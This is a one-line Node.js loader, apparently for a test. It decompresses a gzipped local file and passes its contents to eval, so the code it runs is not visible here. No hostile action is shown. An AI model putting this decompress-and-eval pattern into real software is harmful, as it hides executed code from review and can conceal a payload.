const fs=require('fs'),zlib=require('zlib');const b=zlib.gunzipSync(fs.readFileSync('test883-full.cjs.gz')).toString();eval(b);
